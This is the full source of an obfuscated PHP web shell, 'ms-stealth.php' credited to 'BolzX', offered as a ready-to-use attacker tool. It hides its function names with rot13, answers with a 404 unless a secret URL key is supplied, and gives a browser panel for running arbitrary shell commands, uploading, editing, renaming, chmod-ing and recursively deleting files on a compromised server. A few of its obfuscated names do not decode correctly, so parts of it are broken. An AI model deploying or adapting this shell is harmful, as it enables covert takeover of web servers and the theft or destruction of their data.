<?php
// ms-stealth.php — BolzX v6.5 (Inline Action File & Folder, Anti-WAF, URL Key)
// Coded by BolzX
@set_time_limit(0);
@error_reporting(0);
@ini_set('display_errors', 0);

// 1. Obfuscation
$r = 'str_rot13';
$f = [];
$f['exec'] = $r('rkr');
$f['shell_exec'] = $r('furyy_rkr');
$f['system'] = $r('flfgrz');
$f['passthru'] = $r('cnfFgue');
$f['popen'] = $r('cbcra');
$f['file_get_contents'] = $r('svyr_trg_pbagragf');
$f['file_put_contents'] = $r('svyr_chg_pbagragf');
$f['move_uploaded_file'] = $r('zbir_hcybnqrq_svyr');
$f['scandir'] = $r('fpnaqve');
$f['unlink'] = $r('hayvax');
$f['mkdir'] = $r('zqve');
$f['rmdir'] = $r('ezqve');
$f['rename'] = $r('eranzn');
$f['chmod'] = $r('puez');

// 2. URL Key (GANTI INI)
$url_key = "LojinBang";
$req_key = $_GET['k'] ?? $_POST['k'] ?? '';
if ($req_key !== $url_key) {
    http_response_code(404);
    die();
}

// 3. Recursive Delete Function
function rrmdir($dir) {
    if (is_dir($dir)) {
        $objects = scandir($dir);
        foreach ($objects as $object) {
            if ($object != "." && $object != "..") {
                if (is_dir($dir . "/" . $object) && !is_link($dir . "/" . $object)) {
                    rrmdir($dir . "/" . $object);
                } else {
                    @unlink($dir . "/" . $object);
                }
            }
        }
        return @rmdir($dir);
    }
    return false;
}

// 4. Set CWD
$cwd = isset($_POST['cwd']) ? urldecode($_POST['cwd']) : (isset($_GET['d']) ? urldecode($_GET['d']) : getcwd());
$cwd = realpath($cwd) ?: getcwd();

// 5. Action handler
$msg = "";

if (isset($_FILES['f'])) {
    $target = $cwd . '/' . basename($_FILES['f']['name']);
    if (@$f['move_uploaded_file']($_FILES['f']['tmp_name'], $target)) {
        $msg = "Uploaded: " . basename($_FILES['f']['name']);
    } else {
        $msg = "Upload failed.";
    }
}

if (isset($_POST['create_file']) && !empty($_POST['create_file'])) {
    $new_file = $cwd . '/' . basename($_POST['create_file']);
    if (@$f['file_put_contents']($new_file, "") !== false) {
        $msg = "File created: " . basename($_POST['create_file']);
    } else {
        $msg = "Failed to create file.";
    }
}

if (isset($_POST['create_dir']) && !empty($_POST['create_dir'])) {
    $new_dir = $cwd . '/' . basename($_POST['create_dir']);
    if (@$f['mkdir']($new_dir)) {
        $msg = "Dir created: " . basename($_POST['create_dir']);
    } else {
        $msg = "Failed to create dir.";
    }
}

// Rename (file / dir)
if (isset($_POST['rename_file']) && isset($_POST['rename_to'])) {
    $old = $cwd . '/' . basename($_POST['rename_file']);
    $new = $cwd . '/' . basename($_POST['rename_to']);
    if (@$f['rename']($old, $new)) {
        $msg = "Renamed: " . basename($old) . " -> " . basename($new);
    } else {
        $msg = "Rename failed.";
    }
}

// Chmod (file / dir)
if (isset($_POST['chmod_file']) && isset($_POST['chmod_mode'])) {
    $target = $cwd . '/' . basename($_POST['chmod_file']);
    $mode = octdec($_POST['chmod_mode']);
    if (@$f['chmod']($target, $mode)) {
        $msg = "Chmod: " . basename($target) . " -> " . $_POST['chmod_mode'];
    } else {
        $msg = "Chmod failed.";
    }
}

// Delete (file)
if (isset($_POST['delete_file'])) {
    $delFile = $cwd . '/' . basename($_POST['delete_file']);
    if (@is_file($delFile)) {
        @$f['unlink']($delFile);
        $msg = "Deleted: " . basename($_POST['delete_file']);
    }
}

// Delete (dir, recursive)
if (isset($_POST['delete_dir'])) {
    $delDir = $cwd . '/' . basename($_POST['delete_dir']);
    if (@is_dir($delDir)) {
        if (rrmdir($delDir)) {
            $msg = "Dir deleted (recursive): " . basename($_POST['delete_dir']);
        } else {
            $msg = "Failed to delete dir (permission?).";
        }
    }
}

// Edit (file)
$editFile = null;
$content = null;
if (isset($_POST['edit_file'])) {
    $editFile = $cwd . '/' . basename($_POST['edit_file']);
    if (@is_file($editFile)) {
        $content = @$f['file_get_contents']($editFile);
    }
}

// Save Edit
if (isset($_POST['save_edit']) && isset($_POST['edit_path'])) {
    $savePath = urldecode($_POST['edit_path']);
    if (@$f['file_put_contents']($savePath, $_POST['content']) !== false) {
        $msg = "Saved: " . basename($savePath);
    } else {
        $msg = "Failed to save.";
    }
    $cwd = dirname($savePath);
}

// 6. Command Execution
$output = "";
if (isset($_POST['cmd'])) {
    $cmd = $_POST['cmd'];
    $out = '';
    if (function_exists($f['shell_exec'])) {
        $out = @$f['shell_exec']($cmd . " 2>&1");
    } elseif (function_exists($f['exec'])) {
        @$f['exec']($cmd . " 2>&1", $output);
        $out = implode("\n", $output);
    } elseif (function_exists($f['system'])) {
        ob_start(); @$f['system']($cmd . " 2>&1"); $out = ob_get_clean();
    } elseif (function_exists($f['passthru'])) {
        ob_start(); @$f['passthru']($cmd . " 2>&1"); $out = ob_get_clean();
    } elseif (function_exists($f['popen'])) {
        $handle = @$f['popen']($cmd . " 2>&1", "r");
        if (is_resource($handle)) {
            while (!feof($handle)) { $out .= fread($handle, 1024); }
            pclose($handle);
        }
    }
    $output = $out;
}

// 7. File List
$files = @$f['scandir']($cwd);
$esc = 'htmlspecialchars';

?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>.</title>
    <style>
        body { background: #0d1117; color: #c9d1d9; font-family: monospace; padding: 20px; }
        pre { background: #161b22; padding: 10px; border-radius: 5px; overflow-x: auto; color: #7ee787; }
        input, button, textarea { background: #21262d; color: #fff; border: 1px solid #30363d; padding: 5px; font-family: monospace; }
        a { color: #58a6ff; text-decoration: none; }
        a:hover { text-decoration: underline; }
        .box { border: 1px solid #30363d; padding: 15px; margin-bottom: 15px; border-radius: 5px; }
        table { width: 100%; border-collapse: collapse; text-align: left; }
        th, td { padding: 8px; border-bottom: 1px solid #30363d; }
        .msg { color: #f0883e; margin-bottom: 10px; }
        .footer { text-align: center; margin-top: 30px; color: #8b949e; font-size: 12px; border-top: 1px solid #30363d; padding-top: 10px; }
        .inline-form { display: inline; margin: 0; }
        .btn-mini { padding: 2px 5px; font-size: 11px; cursor: pointer; }
        .input-mini { width: 60px; padding: 2px; font-size: 11px; }
    </style>
</head>
<body>
    <h3># <?= $esc($cwd) ?></h3>
    <?php if ($msg): ?><div class="msg"><?= $esc($msg) ?></div><?php endif; ?>

    <!-- Form CD + Navigasi -->
    <div class="box">
        <form method="POST">
            <input type="hidden" name="k" value="<?= $esc($url_key) ?>">
            <input type="text" name="cwd" value="<?= $esc($cwd) ?>" style="width: 60%;" autocomplete="off">
            <button type="submit">Go</button>
        </form>
        <div style="margin-top: 5px;">
            <a href="?k=<?= urlencode($url_key) ?>&d=<?= urlencode(dirname($cwd)) ?>">[ .. ]</a>
            &nbsp;|&nbsp;
            <a href="?k=<?= urlencode($url_key) ?>&d=<?= urlencode(getcwd()) ?>">[ Home ]</a>
        </div>
    </div>

    <!-- Upload + Create -->
    <div class="box">
        <form method="POST" enctype="multipart/form-data" style="display:inline-block; margin-right: 20px;">
            <input type="hidden" name="k" value="<?= $esc($url_key) ?>">
            <input type="file" name="f">
            <button type="submit">Upload</button>
        </form>
        <form method="POST" style="display:inline-block; margin-right: 20px;">
            <input type="hidden" name="k" value="<?= $esc($url_key) ?>">
            <input type="text" name="create_file" placeholder="file.php" style="width: 120px;">
            <button type="submit">Create File</button>
        </form>
        <form method="POST" style="display:inline-block;">
            <input type="hidden" name="k" value="<?= $esc($url_key) ?>">
            <input type="text" name="create_dir" placeholder="folder" style="width: 120px;">
            <button type="submit">Create Dir</button>
        </form>
    </div>

    <!-- CMD -->
    <div class="box">
        <form method="POST">
            <input type="hidden" name="k" value="<?= $esc($url_key) ?>">
            <input type="text" name="cmd" placeholder="command" style="width: 70%;" autocomplete="off" autofocus>
            <button type="submit">Run</button>
        </form>
        <?php if ($output !== ""): ?>
            <pre><?= $esc($output) ?></pre>
        <?php endif; ?>
    </div>

    <!-- File Manager -->
    <div class="box">
        <h4>File Manager</h4>
        <table>
            <tr><th>Name</th><th>Size</th><th>Action</th></tr>
            <?php if ($files): foreach ($files as $file): if ($file == '.' || $file == '..') continue; ?>
                <?php $path = $cwd . '/' . $file; ?>
                <tr>
                    <td>
                        <?php if (@is_dir($path)): ?>
                            [DIR] <a href="?k=<?= urlencode($url_key) ?>&d=<?= urlencode($path) ?>"><?= $esc($file) ?></a>
                        <?php else: ?>
                            [FILE] <?= $esc($file) ?>
                        <?php endif; ?>
                    </td>
                    <td><?= @is_dir($path) ? "-" : filesize($path) . " b" ?></td>
                    <td>
                        <?php if (!@is_dir($path)): ?>
                            <!-- Edit -->
                            <form method="POST" class="inline-form">
                                <input type="hidden" name="k" value="<?= $esc($url_key) ?>">
                                <input type="hidden" name="edit_file" value="<?= $esc($file) ?>">
                                <button type="submit" class="btn-mini">edit</button>
                            </form>
                            |
                            <!-- Delete -->
                            <form method="POST" class="inline-form" onsubmit="return confirm('Delete <?= $esc($file) ?>?')">
                                <input type="hidden" name="k" value="<?= $esc($url_key) ?>">
                                <input type="hidden" name="delete_file" value="<?= $esc($file) ?>">
                                <button type="submit" class="btn-mini">del</button>
                            </form>
                            |
                            <!-- Rename -->
                            <form method="POST" class="inline-form">
                                <input type="hidden" name="k" value="<?= $esc($url_key) ?>">
                                <input type="hidden" name="rename_file" value="<?= $esc($file) ?>">
                                <input type="text" name="rename_to" placeholder="new name" class="input-mini">
                                <button type="submit" class="btn-mini">ren</button>
                            </form>
                            |
                            <!-- Chmod -->
                            <form method="POST" class="inline-form">
                                <input type="hidden" name="k" value="<?= $esc($url_key) ?>">
                                <input type="hidden" name="chmod_file" value="<?= $esc($file) ?>">
                                <input type="text" name="chmod_mode" placeholder="0755" class="input-mini">
                                <button type="submit" class="btn-mini">chmod</button>
                            </form>
                        <?php else: ?>
                            <!-- Kalau dir, rename + chmod + delete -->
                            <form method="POST" class="inline-form">
                                <input type="hidden" name="k" value="<?= $esc($url_key) ?>">
                                <input type="hidden" name="rename_file" value="<?= $esc($file) ?>">
                                <input type="text" name="rename_to" placeholder="new name" class="input-mini">
                                <button type="submit" class="btn-mini">ren</button>
                            </form>
                            |
                            <form method="POST" class="inline-form">
                                <input type="hidden" name="k" value="<?= $esc($url_key) ?>">
                                <input type="hidden" name="chmod_file" value="<?= $esc($file) ?>">
                                <input type="text" name="chmod_mode" placeholder="0755" class="input-mini">
                                <button type="submit" class="btn-mini">chmod</button>
                            </form>
                            |
                            <form method="POST" class="inline-form" onsubmit="return confirm('Delete folder <?= $esc($file) ?>?')">
                                <input type="hidden" name="k" value="<?= $esc($url_key) ?>">
                                <input type="hidden" name="delete_dir" value="<?= $esc($file) ?>">
                                <button type="submit" class="btn-mini">del</button>
                            </form>
                        <?php endif; ?>
                    </td>
                </tr>
            <?php endforeach; endif; ?>
        </table>
    </div>

    <!-- Edit File Modal -->
    <?php if ($editFile && $content !== null): ?>
    <div class="box">
        <h4>Editing: <?= $esc(basename($editFile)) ?></h4>
        <form method="POST">
            <input type="hidden" name="k" value="<?= $esc($url_key) ?>">
            <input type="hidden" name="edit_path" value="<?= urlencode($editFile) ?>">
            <textarea name="content" rows="15" style="width: 100%;"><?= $esc($content) ?></textarea>
            <button type="submit" name="save_edit">Save</button>
            <a href="?k=<?= urlencode($url_key) ?>&d=<?= urlencode($cwd) ?>" style="display:inline-block; margin-top: 5px;">Cancel</a>
        </form>
    </div>
    <?php endif; ?>

    <div class="footer">
        Coded by BolzX
    </div>
</body>
</html>
